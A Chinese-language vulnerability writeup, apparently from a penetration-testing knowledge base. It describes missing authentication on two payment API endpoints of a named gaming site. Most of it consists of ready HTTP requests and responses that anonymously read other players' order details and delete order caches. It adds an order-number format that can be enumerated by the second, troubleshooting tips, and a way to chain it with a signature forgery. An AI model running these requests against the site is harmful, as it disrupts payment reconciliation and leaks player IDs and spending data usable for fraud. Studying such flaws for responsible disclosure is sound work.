# EaglePOP /api/web/pay/deleteOrderCache 零会话校验（匿名删除任意充值订单缓存）

## 一句话
支付模块 `deleteOrderCache` 与 `getRechargeOrderStatusByOrderNumber` **不做会话校验、也不做归属校验**：
匿名仅凭一个 `orderNumber` 就能删掉该订单的查询缓存、读到订单详情。订单号可预测 → 可批量无效化他人待支付充值单。

## 前置条件
- 无需账号、无需 token、无需 `share` 签名（本靶实测请求头只有 Content-Type / User-Agent / Tid / Channel / Areacode / Language）。
- 只需要一个 `orderNumber`：
  - 格式：`12 位 YYMMDDHHMMSS` + `7 位固定品牌码`
  - 本品牌：`0000111`
  - 实测样本：`2611110727390000111`（2026-11-11 07:27:39 UTC）、`2611110732240000111`、`2611110732310000111`
  - 即按秒可枚举，成本极低。

## 复现步骤（受控四步）

### 1) 造对照样本：用有效玩家 token 建两张单
```http
POST /api/web/pay/recharge HTTP/2
Host: eaglepop.us
Content-Type: application/json
token: <player JWT>

{"amount":"9.99","currency":"USD","payConfigId":30814,"rechargeType":1}
```
回显：
```json
{"code":0,"data":{"orderNumber":"2611110727390000111",
 "payUrl":"https://pay.usgamepay.com/v1/trade/to_pay?order=...",
 "scAmount":"10","gcAmount":"100000"}}
```
再建一张 B 单（用于排除"缓存自然过期"）。

### 2) 匿名读订单（无 token / 无 share）
```http
POST /api/web/pay/getRechargeOrderStatusByOrderNumber HTTP/2
Host: eaglepop.us
Content-Type: application/json

{"orderNumber":"2611110727390000111"}
```
回显：
```json
{"code":0,"data":{"amount":"9.99","channel":61002,"currency":"GC,SC",
 "isFirstRecharge":true,"playerId":110000408,"rechargeCount":8,
 "rechargeSuccess":false}}
```
→ 既无会话校验，也无归属校验（任意 playerId 的订单都能读，含金额/渠道/充值次数）。

### 3) 匿名删缓存
```http
POST /api/web/pay/deleteOrderCache HTTP/2
Host: eaglepop.us
Content-Type: application/json

{"orderNumber":"2611110727390000111"}
```
回显：
```json
{"code":0,"message":"success"}
```
补充：带有效 token、带过期 token、不带 token，三者均返回同样的 success —— 接口不区分会话。

### 4) 回读确认生效
同第 2 步请求：
```json
{"code":0,"message":"success"}
```
`data` 字段整体消失（对比第 2 步），说明删除真实生效而不是接口空转。

### 双单对照（关键，排除自然过期）
```
A = 2611110732240000111   ← 只对 A 调 deleteOrderCache
B = 2611110732310000111   ← 不删
结果：A 无 data；B 仍有 data
```

## 判据
| 现象 | 结论 |
|---|---|
| 无 token 返回 `code=0` 且 `data` 含 playerId | 缺鉴权 + 缺归属校验 |
| `deleteOrderCache` 匿名返回 `{"code":0,"message":"success"}` | 接口可被任意人调用 |
| 删除后同一订单 `data` 消失，对照单仍在 | 删除动作真实生效 |
| 同域 `/api/web/pay/exchange`、`/api/web/pay/checkExchange`、`/api/web/pay/recharge` 匿名返回 401 `"Not logged in, please log in first"` | 会话校验并非全局失效，是这两个接口自身的缺陷 |
| 返回 `10301000 "Parameter validation failed"` | 网关 share 签名层拦截，与鉴权无关；先补签名再判鉴权 |

## 影响
1. **匿名批量无效化**：订单号按秒可枚举，攻击者批量调 `deleteOrderCache`，让他人已付款/待付款的充值单在系统里查不到 → 支付回调与对账匹配失败、款项挂起。
2. **匿名订单信息读取**：`getRechargeOrderStatusByOrderNumber` 泄露 playerId、金额、渠道、充值次数、是否首充 —— 可用于玩家画像与定向诈骗。
3. 与资金面关系：只影响充值侧订单匹配与对账，本次未观测到可直接提现/出金；不要写成"可直接盗刷"。

## 失败时的常见原因
- 订单号格式不符（非 19 位 / 品牌码段不对）：接口仍回 success，但实际未命中，需用自建订单校准格式。
- 单样本判定：无法区分"被删"和"缓存自然过期"，必须双单对照。
- 执行机有系统代理：200 可能来自代理/边缘缓存，需 `--noproxy '*'` 直连复测。
- 误把 `10301000` 当鉴权失败：那是网关签名/参数校验层，需看是否有 `401 Not logged in` 才是会话层。

## 与既有条目的边界
- KB `eaglepop-vpbet-share-signature-offline-forgery-md5`（vpbet1.us）：讲的是 `/api/web/**` 网关 `share` 签名可离线伪造，绕过的是**网关参数校验层**，并注明"用户态接口仍校验登录态"。
- 本条（eaglepop.us）：`deleteOrderCache` / `getRechargeOrderStatusByOrderNumber` **本身没有会话校验**，连 `share` 都不需要，直接匿名命中 —— 是业务接口鉴权缺失，不是签名绕过。
- 两者可串联：先伪造 `share` 越过网关，再打这两个接口；但本靶不需要前者。
